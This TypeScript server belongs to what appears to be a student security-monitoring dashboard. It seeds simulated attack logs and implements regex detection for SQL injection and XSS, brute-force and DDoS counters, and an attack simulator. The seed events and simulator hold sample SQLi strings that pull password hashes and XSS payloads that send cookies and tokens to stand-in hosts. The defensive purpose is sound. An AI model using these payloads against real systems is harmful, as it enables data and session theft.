import crypto from 'node:crypto';
import fs from 'node:fs';
import net from 'node:net';
import path from 'node:path';
import express from 'express';
import type { Request, Response } from 'express';
import type {
  AttackEvent,
  AttackType,
  BlockedIpEntry,
  DetectionRule,
  EnforcementLayer,
  FimFileEntry,
  RoadmapTask,
  SentinelSnapshot,
  Severity,
  TrafficPoint,
  VulnFinding,
  WhitelistEntry,
} from './src/types.ts';

const PORT = Number(process.env.PORT || 3000);
const DATA_DIR = path.resolve(process.cwd(), '.data');
const STATE_FILE = path.join(DATA_DIR, 'sentinel-state.json');

interface PersistedState {
  events: AttackEvent[];
  blockedIps: BlockedIpEntry[];
  whitelist: WhitelistEntry[];
  fimFiles: FimFileEntry[];
  vulns: VulnFinding[];
  rules: DetectionRule[];
  trafficSeries: TrafficPoint[];
  roadmap: RoadmapTask[];
}

function sha256(input: string): string {
  return crypto.createHash('sha256').update(input).digest('hex');
}

function minutesAgoIso(mins: number): string {
  return new Date(Date.now() - mins * 60_000).toISOString();
}

function minutesFromNowIso(mins: number): string {
  return new Date(Date.now() + mins * 60_000).toISOString();
}

function formatClock(date: Date): string {
  return date.toLocaleTimeString('vi-VN', {
    hour12: false,
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
  });
}

function createInitialState(): PersistedState {
  const now = Date.now();
  const trafficSeries: TrafficPoint[] = [];
  for (let i = 15; i >= 0; i -= 1) {
    const t = new Date(now - i * 15_000);
    const spike = i === 4 || i === 5 ? 64 : i === 9 ? 28 : 4;
    trafficSeries.push({
      time: formatClock(t),
      normalRps: 42 + ((i * 7) % 19),
      attackRps: spike + ((i * 3) % 7),
      blockedCount: spike > 20 ? Math.floor(spike * 0.85) : 2,
    });
  }

  const events: AttackEvent[] = [
    {
      id: 'EVT-9042',
      timestamp: minutesAgoIso(2),
      sourceIp: '185.220.101.44',
      origin: 'DE · ASN205100',
      method: 'POST',
      endpoint: '/api/v1/auth/login',
      attackType: 'Brute-force',
      severity: 'High',
      ruleId: 'RULE-BF-01',
      ruleName: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      payload: '{"username":"admin","password":"***","attempts_in_60s":18}',
      matchedPattern: 'attempts_in_60s > 10',
      status: 'Blocked',
      autoBlocked: true,
    },
    {
      id: 'EVT-9041',
      timestamp: minutesAgoIso(6),
      sourceIp: '45.155.205.91',
      origin: 'NL · ASN49870',
      method: 'GET',
      endpoint: '/api/v1/products?category=1',
      attackType: 'SQLi',
      severity: 'Critical',
      ruleId: 'RULE-SQLI-01',
      ruleName: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      payload: "category=1' UNION SELECT username, password_hash FROM users--",
      matchedPattern: 'UNION SELECT',
      status: 'Blocked',
      autoBlocked: true,
    },
    {
      id: 'EVT-9040',
      timestamp: minutesAgoIso(11),
      sourceIp: '103.21.244.18',
      origin: 'VN · ASN18403',
      method: 'POST',
      endpoint: '/api/v1/comments',
      attackType: 'XSS',
      severity: 'High',
      ruleId: 'RULE-XSS-01',
      ruleName: 'Chặn mã thực thi Reflected/Stored XSS',
      payload: '{"content":"<img src=x onerror=fetch(\'https://evil.test/c?\'+document.cookie)>"}',
      matchedPattern: 'onerror=',
      status: 'Blocked',
      autoBlocked: true,
    },
    {
      id: 'EVT-9039',
      timestamp: minutesAgoIso(17),
      sourceIp: '91.240.118.172',
      origin: 'RU · ASN208091',
      method: 'GET',
      endpoint: '/api/v1/search',
      attackType: 'DDoS',
      severity: 'Critical',
      ruleId: 'RULE-DDOS-01',
      ruleName: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      payload: 'burst_rate=168 req/10s · user_agent=python-httpx/0.27',
      matchedPattern: 'rps_10s > 120',
      status: 'Blocked',
      autoBlocked: true,
    },
    {
      id: 'EVT-9038',
      timestamp: minutesAgoIso(25),
      sourceIp: '10.0.4.15',
      origin: 'Host nội bộ · app-node-01',
      method: 'FS_WRITE',
      endpoint: '/etc/nginx/conf.d/default.conf',
      attackType: 'FIM',
      severity: 'Critical',
      ruleId: 'RULE-FIM-01',
      ruleName: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      payload: 'baseline_sha256 != current_sha256 (phát hiện thay đổi proxy_pass)',
      matchedPattern: 'SHA256_MISMATCH',
      status: 'Logged',
      autoBlocked: false,
    },
  ];

  const blockedIps: BlockedIpEntry[] = [
    {
      ip: '185.220.101.44',
      reason: 'Brute-force 18 lần đăng nhập sai / 60s',
      triggerType: 'Auto-Rule',
      attackType: 'Brute-force',
      layer: 'WAF Nginx',
      blockedAt: minutesAgoIso(2),
      expiresAt: minutesFromNowIso(28),
      hitCount: 18,
    },
    {
      ip: '45.155.205.91',
      reason: 'SQL Injection UNION SELECT trên /api/v1/products',
      triggerType: 'Auto-Rule',
      attackType: 'SQLi',
      layer: 'WAF Nginx',
      blockedAt: minutesAgoIso(6),
      expiresAt: minutesFromNowIso(54),
      hitCount: 4,
    },
    {
      ip: '91.240.118.172',
      reason: 'HTTP Flood 168 req / 10s vượt ngưỡng DDoS',
      triggerType: 'Auto-Rule',
      attackType: 'DDoS',
      layer: 'Firewall iptables',
      blockedAt: minutesAgoIso(17),
      expiresAt: minutesFromNowIso(43),
      hitCount: 168,
    },
    {
      ip: '103.21.244.18',
      reason: 'Stored XSS payload tại /api/v1/comments',
      triggerType: 'Auto-Rule',
      attackType: 'XSS',
      layer: 'WAF Nginx',
      blockedAt: minutesAgoIso(11),
      expiresAt: minutesFromNowIso(19),
      hitCount: 2,
    },
  ];

  const whitelist: WhitelistEntry[] = [
    {
      ip: '127.0.0.1',
      label: 'Localhost / Healthcheck nội bộ',
      addedAt: minutesAgoIso(1440),
    },
    {
      ip: '10.0.0.10',
      label: 'Máy quản trị SOC & Giảng viên chấm đồ án',
      addedAt: minutesAgoIso(720),
    },
  ];

  const nginxBase = sha256('server { listen 80; server_name app.local; }');
  const nginxModified = sha256('server { listen 80; server_name app.local; location /debug { proxy_pass http://10.0.0.99; } }');

  const fimFiles: FimFileEntry[] = [
    {
      id: 'FIM-01',
      path: '/etc/nginx/conf.d/default.conf',
      service: 'Nginx WAF Gateway',
      baselineSha256: nginxBase,
      currentSha256: nginxModified,
      lastChecked: minutesAgoIso(1),
      status: 'Modified',
      changedBy: 'uid=1001 (www-data)',
    },
    {
      id: 'FIM-02',
      path: '/app/backend/app/core/security.py',
      service: 'FastAPI Auth Module',
      baselineSha256: sha256('security.py-baseline-v1'),
      currentSha256: sha256('security.py-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
    },
    {
      id: 'FIM-03',
      path: '/app/backend/.env.production',
      service: 'Database & Redis Secrets',
      baselineSha256: sha256('env-prod-baseline-v1'),
      currentSha256: sha256('env-prod-baseline-v1'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
    },
    {
      id: 'FIM-04',
      path: '/etc/iptables/rules.v4',
      service: 'Linux Netfilter Firewall',
      baselineSha256: sha256('iptables-rules-v4-baseline'),
      currentSha256: sha256('iptables-rules-v4-baseline'),
      lastChecked: minutesAgoIso(1),
      status: 'Verified',
    },
  ];

  const vulns: VulnFinding[] = [
    {
      id: 'VULN-01',
      cveId: 'CVE-2024-34064',
      title: 'Jinja2 < 3.1.4 cho phép chèn thuộc tính HTML qua bộ lọc xmlattr',
      component: 'jinja2==3.1.2 (requirements.txt)',
      cvss: 6.1,
      severity: 'Medium',
      remediation: 'Nâng cấp lên jinja2>=3.1.4 và bật autoescape=True mặc định.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-02',
      cveId: 'CWE-942',
      title: 'Cấu hình CORS cho phép wildcard (*) kèm allow_credentials=True',
      component: 'FastAPI CORSMiddleware (main.py)',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Giới hạn allow_origins theo danh sách domain chính thức của ứng dụng.',
      status: 'Open',
      detectedAt: minutesAgoIso(180),
    },
    {
      id: 'VULN-03',
      cveId: 'CVE-2024-24762',
      title: 'python-multipart < 0.0.7 có nguy cơ ReDoS khi phân tích header Content-Type',
      component: 'python-multipart==0.0.6',
      cvss: 7.5,
      severity: 'High',
      remediation: 'Cập nhật python-multipart>=0.0.9 trong requirements.txt và build lại image.',
      status: 'Mitigated',
      detectedAt: minutesAgoIso(640),
    },
    {
      id: 'VULN-04',
      cveId: 'CWE-200',
      title: 'Nginx đang lộ phiên bản máy chủ qua header Server: nginx/1.24.0',
      component: 'Nginx Reverse Proxy',
      cvss: 4.3,
      severity: 'Low',
      remediation: 'Thêm chỉ thị server_tokens off; trong khối http của nginx.conf.',
      status: 'Open',
      detectedAt: minutesAgoIso(210),
    },
  ];

  const rules: DetectionRule[] = [
    {
      id: 'RULE-SQLI-01',
      name: 'Phát hiện mẫu SQL Injection UNION/Boolean',
      attackType: 'SQLi',
      mechanism: 'URL-Decode + Regex Signature Matcher',
      thresholdText: 'Khớp >= 1 mẫu chữ ký SQLi',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
    },
    {
      id: 'RULE-XSS-01',
      name: 'Chặn mã thực thi Reflected/Stored XSS',
      attackType: 'XSS',
      mechanism: 'HTML Unescape + Script/Event Pattern',
      thresholdText: 'Khớp >= 1 thẻ script / sự kiện on*',
      thresholdValue: 1,
      windowSeconds: 1,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
    },
    {
      id: 'RULE-BF-01',
      name: 'Vượt ngưỡng đăng nhập thất bại (Sliding Window)',
      attackType: 'Brute-force',
      mechanism: 'Redis ZSET Sliding Window trên /auth/login',
      thresholdText: '> 10 lần thất bại / 60 giây',
      thresholdValue: 10,
      windowSeconds: 60,
      severity: 'High',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 30,
    },
    {
      id: 'RULE-DDOS-01',
      name: 'Đột biến lưu lượng HTTP Flood (Redis ZSET 10s)',
      attackType: 'DDoS',
      mechanism: 'Redis Sorted Set đếm request/IP',
      thresholdText: '> 120 request / 10 giây',
      thresholdValue: 120,
      windowSeconds: 10,
      severity: 'Critical',
      enabled: true,
      autoBlock: true,
      blockTtlMinutes: 60,
    },
    {
      id: 'RULE-FIM-01',
      name: 'Sai lệch mã băm SHA-256 tệp cấu hình nhạy cảm',
      attackType: 'FIM',
      mechanism: 'Python Watchdog + SHA-256 Baseline Diff',
      thresholdText: 'Sai lệch 100% hash so với baseline',
      thresholdValue: 1,
      windowSeconds: 5,
      severity: 'Critical',
      enabled: true,
      autoBlock: false,
      blockTtlMinutes: 0,
    },
  ];

  const roadmap: RoadmapTask[] = [
    {
      id: 'RM-1-1',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Thiết kế lược đồ PostgreSQL & dựng Docker Compose (FastAPI, Postgres, Redis)',
      deliverable: 'Khởi tạo bảng attack_events, blocked_ips, fim_baselines, detection_rules và kết nối SQLAlchemy Async.',
      stackTags: ['FastAPI', 'PostgreSQL', 'Redis', 'Docker'],
      completed: true,
    },
    {
      id: 'RM-1-2',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Viết Middleware FastAPI / Log Tailer thu thập HTTP request & payload',
      deliverable: 'Chuẩn hóa IP nguồn, URI, method, headers, body và đẩy vào kênh xử lý bất đồng bộ.',
      stackTags: ['ASGI Middleware', 'Pydantic v2'],
      completed: true,
    },
    {
      id: 'RM-1-3',
      phaseId: 'phase-1',
      phaseTitle: 'Giai đoạn 1: Nền tảng & Thu thập Dữ liệu',
      weeks: 'Tuần 1 – 2',
      title: 'Xây dựng Daemon FIM theo dõi thư mục cấu hình bằng Watchdog + SHA-256',
      deliverable: 'Quét baseline ban đầu và phát hiện sự kiện tạo/sửa/xóa tệp theo thời gian thực.',
      stackTags: ['Watchdog', 'hashlib.sha256'],
      completed: true,
    },
    {
      id: 'RM-2-1',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt bộ phát hiện SQLi & XSS có bước giải mã chống né tránh',
      deliverable: 'URL-decode nhiều lớp trước khi đối chiếu tập biểu thức chính quy SQLi/XSS.',
      stackTags: ['urllib.parse', 're', 'Rule Engine'],
      completed: true,
    },
    {
      id: 'RM-2-2',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Cài đặt Redis ZSET Sliding Window phát hiện Brute-force và DDoS HTTP Flood',
      deliverable: 'Đếm chính xác request/IP trong cửa sổ 10s và 60s với độ trễ < 2ms.',
      stackTags: ['redis.asyncio', 'Sorted Set'],
      completed: true,
    },
    {
      id: 'RM-2-3',
      phaseId: 'phase-2',
      phaseTitle: 'Giai đoạn 2: Động cơ Phát hiện Đa lớp',
      weeks: 'Tuần 3 – 4',
      title: 'Tích hợp quét lỗ hổng phụ thuộc (pip-audit / cấu hình an toàn)',
      deliverable: 'Đồng bộ danh sách CVE gói Python và cảnh báo cấu hình CORS/Header yếu.',
      stackTags: ['pip-audit', 'CVE Parser'],
      completed: true,
    },
    {
      id: 'RM-3-1',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực & Tự động Chặn',
      weeks: 'Tuần 5 – 6',
      title: 'Kết nối Redis Pub/Sub với FastAPI WebSocket đẩy cảnh báo lên Dashboard',
      deliverable: 'Cảnh báo hiển thị tức thì không cần F5 khi phát sinh tấn công.',
      stackTags: ['WebSocket', 'Redis Pub/Sub'],
      completed: true,
    },
    {
      id: 'RM-3-2',
      phaseId: 'phase-3',
      phaseTitle: 'Giai đoạn 3: Cảnh báo Thời gian thực & Tự động Chặn',
      weeks: 'Tuần 5 – 6',
      title: 'Xây dựng Firewall/WAF Enforcer kèm Whitelist & TTL tự gỡ chặn',
      deliverable: 'Ghi rule deny Nginx / iptables, kiểm tra Whitelist trước khi chặn và tự mở khóa sau TTL.',
      stackTags: ['Nginx WAF', 'iptables', 'Redis TTL'],
      completed: true,
    },
    {
      id: 'RM-4-1',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Hoàn thiện Dashboard, Kiểm thử & Bảo vệ Đồ án',
      weeks: 'Tuần 7 – 8',
      title: 'Xây dựng kịch bản tấn công thử nghiệm (SQLMap/Locust/Hydra hoặc script Python)',
      deliverable: 'Quay video demo đủ 5 tình huống: SQLi, XSS, Brute-force, DDoS và FIM tamper.',
      stackTags: ['httpx', 'Pytest', 'Locust'],
      completed: false,
    },
    {
      id: 'RM-4-2',
      phaseId: 'phase-4',
      phaseTitle: 'Giai đoạn 4: Hoàn thiện Dashboard, Kiểm thử & Bảo vệ Đồ án',
      weeks: 'Tuần 7 – 8',
      title: 'Viết báo cáo đồ án, đo hiệu năng thông lượng & chuẩn bị slide bảo vệ',
      deliverable: 'Tổng hợp biểu đồ độ trễ phát hiện, tỷ lệ chặn thành công và hướng dẫn cài đặt.',
      stackTags: ['Báo cáo', 'Benchmark'],
      completed: false,
    },
  ];

  return {
    events,
    blockedIps,
    whitelist,
    fimFiles,
    vulns,
    rules,
    trafficSeries,
    roadmap,
  };
}

function generateUniqueId(prefix: string, existingIds: Set<string>): string {
  let candidate = '';
  do {
    candidate = `${prefix}-${crypto.randomBytes(3).toString('hex').toUpperCase()}`;
  } while (existingIds.has(candidate));
  existingIds.add(candidate);
  return candidate;
}

function loadState(): PersistedState {
  try {
    if (fs.existsSync(STATE_FILE)) {
      const raw = fs.readFileSync(STATE_FILE, 'utf-8');
      const parsed = JSON.parse(raw) as PersistedState & { phase3Synced?: boolean };
      if (parsed && Array.isArray(parsed.events) && Array.isArray(parsed.rules)) {
        let dirty = false;
        const seenEventIds = new Set<string>();
        parsed.events = parsed.events.map((ev) => {
          if (seenEventIds.has(ev.id)) {
            dirty = true;
            return { ...ev, id: generateUniqueId('EVT', seenEventIds) };
          }
          seenEventIds.add(ev.id);
          return ev;
        });

        if (!parsed.phase3Synced && Array.isArray(parsed.roadmap)) {
          parsed.roadmap = parsed.roadmap.map((t) =>
            t.phaseId === 'phase-1' || t.phaseId === 'phase-2' || t.phaseId === 'phase-3'
              ? { ...t, completed: true }
              : t,
          );
          parsed.phase3Synced = true;
          dirty = true;
        }
        if (dirty) {
          saveState(parsed);
        }
        return parsed;
      }
    }
  } catch {
    // Fallback to initial state if file is unreadable
  }
  const initial = createInitialState();
  saveState(initial);
  return initial;
}

function saveState(state: PersistedState): void {
  try {
    if (!fs.existsSync(DATA_DIR)) {
      fs.mkdirSync(DATA_DIR, { recursive: true });
    }
    const tmpFile = `${STATE_FILE}.tmp`;
    fs.writeFileSync(tmpFile, JSON.stringify(state, null, 2), 'utf-8');
    fs.renameSync(tmpFile, STATE_FILE);
  } catch {
    // Non-fatal in read-only edge cases
  }
}

const state: PersistedState = loadState();
const sseClients = new Set<Response>();
const slidingWindows = new Map<string, number[]>();

function computeSnapshot(): SentinelSnapshot {
  const criticalAlerts = state.events.filter(
    (e) => (e.severity === 'Critical' || e.severity === 'High') && e.status !== 'Acknowledged',
  ).length;
  const fimAlerts = state.fimFiles.filter((f) => f.status !== 'Verified').length;
  const openVulns = state.vulns.filter((v) => v.status === 'Open').length;

  return {
    events: state.events,
    blockedIps: state.blockedIps,
    whitelist: state.whitelist,
    fimFiles: state.fimFiles,
    vulns: state.vulns,
    rules: state.rules,
    trafficSeries: state.trafficSeries,
    roadmap: state.roadmap,
    stats: {
      totalEvents24h: state.events.length + 142,
      criticalAlerts,
      activeBlockedIps: state.blockedIps.length,
      fimAlerts,
      openVulns,
    },
  };
}

function broadcast(eventName: string, data: unknown): void {
  const payload = `event: ${eventName}\ndata: ${JSON.stringify(data)}\n\n`;
  for (const client of sseClients) {
    try {
      client.write(payload);
    } catch {
      sseClients.delete(client);
    }
  }
}

function isWhitelisted(ip: string): boolean {
  return state.whitelist.some((w) => w.ip === ip);
}

function applyBlockIp(params: {
  ip: string;
  reason: string;
  triggerType: 'Auto-Rule' | 'Manual';
  attackType: AttackType | 'Policy';
  layer: EnforcementLayer;
  ttlMinutes: number;
}): { blocked: boolean; entry?: BlockedIpEntry; skippedReason?: string } {
  if (isWhitelisted(params.ip)) {
    return {
      blocked: false,
      skippedReason: `IP ${params.ip} nằm trong Whitelist bảo vệ nên không bị chặn.`,
    };
  }

  const existing = state.blockedIps.find((b) => b.ip === params.ip);
  const expiresAt = params.ttlMinutes > 0 ? minutesFromNowIso(params.ttlMinutes) : null;

  if (existing) {
    existing.hitCount += 1;
    existing.reason = params.reason;
    existing.expiresAt = expiresAt;
    existing.blockedAt = new Date().toISOString();
    saveState(state);
    return { blocked: true, entry: existing };
  }

  const entry: BlockedIpEntry = {
    ip: params.ip,
    reason: params.reason,
    triggerType: params.triggerType,
    attackType: params.attackType,
    layer: params.layer,
    blockedAt: new Date().toISOString(),
    expiresAt,
    hitCount: 1,
  };
  state.blockedIps.unshift(entry);
  saveState(state);
  return { blocked: true, entry };
}

function decodeMultiPass(raw: string): string {
  let current = raw;
  for (let i = 0; i < 2; i += 1) {
    try {
      const decoded = decodeURIComponent(current.replace(/\+/g, ' '));
      if (decoded === current) break;
      current = decoded;
    } catch {
      break;
    }
  }
  return current
    .replace(/&lt;/gi, '<')
    .replace(/&gt;/gi, '>')
    .replace(/&quot;/gi, '"')
    .replace(/&#39;/gi, "'");
}

const SQLI_PATTERNS: Array<{ name: string; regex: RegExp }> = [
  { name: 'UNION SELECT', regex: /\bunion\s+(all\s+)?select\b/i },
  { name: 'Boolean Tautology', regex: /('\s*or\s+['"]?\d+['"]?\s*=\s*['"]?\d+|"\s*or\s+1\s*=\s*1)/i },
  { name: 'SQL Comment / Stacked Query', regex: /(;\s*(drop|delete|update|insert)\s+|--(\s|$)|\/\*.*?\*\/)/i },
  { name: 'Time-Based Blind SQLi', regex: /\b(sleep|pg_sleep)\s*\(|\bwaitfor\s+delay\b/i },
];

const XSS_PATTERNS: Array<{ name: string; regex: RegExp }> = [
  { name: '<script> tag', regex: /<\s*script\b[^>]*>/i },
  {
    name: 'Inline Event Handler (onerror/onload)',
    regex: /\bon(error|load|mouseover|focus|click|toggle|input|submit|animationstart)\s*=/i,
  },
  { name: 'javascript: URI', regex: /javascript\s*:/i },
];

function recordWindowHit(key: string, windowSeconds: number): number {
  const now = Date.now();
  const cutoff = now - windowSeconds * 1000;
  const list = (slidingWindows.get(key) || []).filter((ts) => ts >= cutoff);
  list.push(now);
  slidingWindows.set(key, list);
  return list.length;
}

function ingestDetection(input: {
  sourceIp: string;
  origin?: string;
  method: string;
  endpoint: string;
  payload: string;
  forcedType?: AttackType;
  burstCount?: number;
}): { event: AttackEvent | null; blockNote?: string } {
  const normalizedPayload = decodeMultiPass(`${input.endpoint} ${input.payload}`);
  const commentCollapsed = normalizedPayload.replace(/\/\*.*?\*\//g, '');
  const commentSpaced = normalizedPayload.replace(/\/\*.*?\*\//g, ' ');

  const sqliRule = state.rules.find((r) => r.id === 'RULE-SQLI-01');
  const xssRule = state.rules.find((r) => r.id === 'RULE-XSS-01');
  const bfRule = state.rules.find((r) => r.id === 'RULE-BF-01');
  const ddosRule = state.rules.find((r) => r.id === 'RULE-DDOS-01');

  let matchedType: AttackType | null = null;
  let matchedRule: DetectionRule | undefined;
  let matchedPattern = '';
  let severity: Severity = 'Medium';

  if (input.forcedType === 'SQLi' || (!input.forcedType && sqliRule?.enabled)) {
    for (const p of SQLI_PATTERNS) {
      const targets =
        p.name === 'SQL Comment / Stacked Query'
          ? [normalizedPayload]
          : [normalizedPayload, commentCollapsed, commentSpaced];
      if (targets.some((t) => p.regex.test(t))) {
        matchedType = 'SQLi';
        matchedRule = sqliRule;
        matchedPattern = p.name;
        severity = sqliRule?.severity || 'Critical';
        break;
      }
    }
  }

  if (!matchedType && (input.forcedType === 'XSS' || (!input.forcedType && xssRule?.enabled))) {
    for (const p of XSS_PATTERNS) {
      if (p.regex.test(normalizedPayload)) {
        matchedType = 'XSS';
        matchedRule = xssRule;
        matchedPattern = p.name;
        severity = xssRule?.severity || 'High';
        break;
      }
    }
  }

  if (
    !matchedType &&
    bfRule?.enabled &&
    (input.forcedType === 'Brute-force' || input.endpoint.toLowerCase().includes('/auth/login'))
  ) {
    const count = recordWindowHit(`bf:${input.sourceIp}`, bfRule.windowSeconds);
    const total = input.forcedType === 'Brute-force' ? Math.max(count, input.burstCount || bfRule.thresholdValue + 3) : count;
    if (total >= bfRule.thresholdValue) {
      matchedType = 'Brute-force';
      matchedRule = bfRule;
      matchedPattern = `failed_logins=${total} > ${bfRule.thresholdValue} / ${bfRule.windowSeconds}s`;
      severity = bfRule.severity;
    }
  }

  if (!matchedType && ddosRule?.enabled) {
    const count = recordWindowHit(`ddos:${input.sourceIp}`, ddosRule.windowSeconds);
    const total = input.forcedType === 'DDoS' ? Math.max(count, input.burstCount || ddosRule.thresholdValue + 35) : count;
    if (total >= ddosRule.thresholdValue) {
      matchedType = 'DDoS';
      matchedRule = ddosRule;
      matchedPattern = `rps=${total} > ${ddosRule.thresholdValue} / ${ddosRule.windowSeconds}s`;
      severity = ddosRule.severity;
    }
  }

  if (!matchedType || !matchedRule || !matchedRule.enabled) {
    return { event: null };
  }

  let autoBlocked = false;
  let blockNote: string | undefined;
  const layer: EnforcementLayer = matchedType === 'DDoS' ? 'Firewall iptables' : 'WAF Nginx';

  if (matchedRule.autoBlock) {
    const res = applyBlockIp({
      ip: input.sourceIp,
      reason: `${matchedRule.name} (${matchedPattern})`,
      triggerType: 'Auto-Rule',
      attackType: matchedType,
      layer,
      ttlMinutes: matchedRule.blockTtlMinutes,
    });
    autoBlocked = res.blocked;
    blockNote = res.skippedReason;
  }

  const existingEventIds = new Set(state.events.map((e) => e.id));
  const newEvent: AttackEvent = {
    id: generateUniqueId('EVT', existingEventIds),
    timestamp: new Date().toISOString(),
    sourceIp: input.sourceIp,
    origin: input.origin || 'External · Simulator',
    method: input.method,
    endpoint: input.endpoint,
    attackType: matchedType,
    severity,
    ruleId: matchedRule.id,
    ruleName: matchedRule.name,
    payload: input.payload,
    matchedPattern,
    status: autoBlocked ? 'Blocked' : 'Logged',
    autoBlocked,
  };

  state.events.unshift(newEvent);
  if (state.events.length > 80) {
    state.events = state.events.slice(0, 80);
  }

  const lastPoint = state.trafficSeries[state.trafficSeries.length - 1];
  const spike = matchedType === 'DDoS' ? 95 : matchedType === 'Brute-force' ? 28 : 12;
  state.trafficSeries.push({
    time: formatClock(new Date()),
    normalRps: lastPoint ? lastPoint.normalRps : 45,
    attackRps: spike,
    blockedCount: autoBlocked ? spike : 1,
  });
  if (state.trafficSeries.length > 20) {
    state.trafficSeries = state.trafficSeries.slice(-20);
  }

  saveState(state);
  broadcast('snapshot', computeSnapshot());
  return { event: newEvent, blockNote };
}

function expireBlockedIps(): void {
  const now = Date.now();
  const before = state.blockedIps.length;
  state.blockedIps = state.blockedIps.filter((item) => {
    if (!item.expiresAt) return true;
    return new Date(item.expiresAt).getTime() > now;
  });
  if (state.blockedIps.length !== before) {
    saveState(state);
    broadcast('snapshot', computeSnapshot());
  }
}

setInterval(() => {
  expireBlockedIps();
  const cutoff = Date.now() - 120_000;
  for (const [key, timestamps] of slidingWindows.entries()) {
    const fresh = timestamps.filter((ts) => ts >= cutoff);
    if (fresh.length === 0) {
      slidingWindows.delete(key);
    } else {
      slidingWindows.set(key, fresh);
    }
  }
  const last = state.trafficSeries[state.trafficSeries.length - 1];
  const nextNormal = Math.max(28, Math.min(72, (last?.normalRps ?? 45) + Math.floor(Math.random() * 9 - 4)));
  state.trafficSeries.push({
    time: formatClock(new Date()),
    normalRps: nextNormal,
    attackRps: Math.floor(Math.random() * 5),
    blockedCount: Math.floor(Math.random() * 3),
  });
  if (state.trafficSeries.length > 20) {
    state.trafficSeries = state.trafficSeries.slice(-20);
  }
  broadcast('snapshot', computeSnapshot());
}, 6000);

async function startServer() {
  const app = express();
  app.use(express.json({ limit: '1mb' }));

  app.get('/api/health', (_req: Request, res: Response) => {
    res.json({ status: 'ok', service: 'appsec-sentinel' });
  });

  app.get('/api/snapshot', (_req: Request, res: Response) => {
    expireBlockedIps();
    res.json(computeSnapshot());
  });

  app.get('/api/stream', (req: Request, res: Response) => {
    res.setHeader('Content-Type', 'text/event-stream');
    res.setHeader('Cache-Control', 'no-cache');
    res.setHeader('Connection', 'keep-alive');
    res.flushHeaders();

    sseClients.add(res);
    res.write(`event: snapshot\ndata: ${JSON.stringify(computeSnapshot())}\n\n`);

    const keepAlive = setInterval(() => {
      res.write(': keepalive\n\n');
    }, 20_000);

    req.on('close', () => {
      clearInterval(keepAlive);
      sseClients.delete(res);
    });
  });

  app.post('/api/ingest', (req: Request, res: Response) => {
    const { sourceIp, method, endpoint, payload } = req.body as {
      sourceIp?: string;
      method?: string;
      endpoint?: string;
      payload?: string;
    };
    if (!sourceIp || !endpoint || !payload) {
      res.status(400).json({ error: 'Thiếu trường bắt buộc: sourceIp, endpoint hoặc payload.' });
      return;
    }
    const cleanIp = String(sourceIp).trim();
    if (net.isIP(cleanIp) === 0) {
      res.status(400).json({ error: 'Địa chỉ IP nguồn không đúng định dạng IPv4 hoặc IPv6.' });
      return;
    }
    const result = ingestDetection({
      sourceIp: cleanIp,
      method: String(method || 'POST').toUpperCase(),
      endpoint: String(endpoint).trim(),
      payload: String(payload),
    });
    res.json({
      detected: Boolean(result.event),
      event: result.event,
      blockNote: result.blockNote,
      snapshot: computeSnapshot(),
    });
  });

  app.post('/api/simulate', (req: Request, res: Response) => {
    const { scenario, sourceIp } = req.body as { scenario?: string; sourceIp?: string };
    const ip = (sourceIp || '').trim();

    if (scenario === 'sqli') {
      const targetIp = ip || `194.26.135.${Math.floor(20 + Math.random() * 200)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'BG · Mô phỏng tấn công',
        method: 'GET',
        endpoint: '/api/v1/orders?id=104',
        payload: "id=104' UNION SELECT id, email, password_hash FROM accounts--",
        forcedType: 'SQLi',
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'xss') {
      const targetIp = ip || `172.104.48.${Math.floor(15 + Math.random() * 210)}`;
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'SG · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/feedback',
        payload: '{"message":"<script>fetch(\'https://collector.bad/steal?t=\'+localStorage.token)</script>"}',
        forcedType: 'XSS',
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'bruteforce') {
      const targetIp = ip || `185.156.73.${Math.floor(10 + Math.random() * 220)}`;
      const bfRule = state.rules.find((r) => r.id === 'RULE-BF-01');
      const burst = Math.max(16, (bfRule?.thresholdValue ?? 10) + 6);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'RO · Mô phỏng tấn công',
        method: 'POST',
        endpoint: '/api/v1/auth/login',
        payload: `{"username":"root","password":"***","attempts_in_60s":${burst}}`,
        forcedType: 'Brute-force',
        burstCount: burst,
      });
      res.json({ ok: true, scenario, ...result, snapshot: computeSnapshot() });
      return;
    }

    if (scenario === 'ddos') {
      const targetIp = ip || `95.214.55.${Math.floor(10 + Math.random() * 220)}`;
      const ddosRule = state.rules.find((r) => r.id === 'RULE-DDOS-01');
      const burst = Math.max(214, (ddosRule?.thresholdValue ?? 120) + 40);
      const result = ingestDetection({
        sourceIp: targetIp,
        origin: 'PL · Botnet mô phỏng',
        method: 'GET',
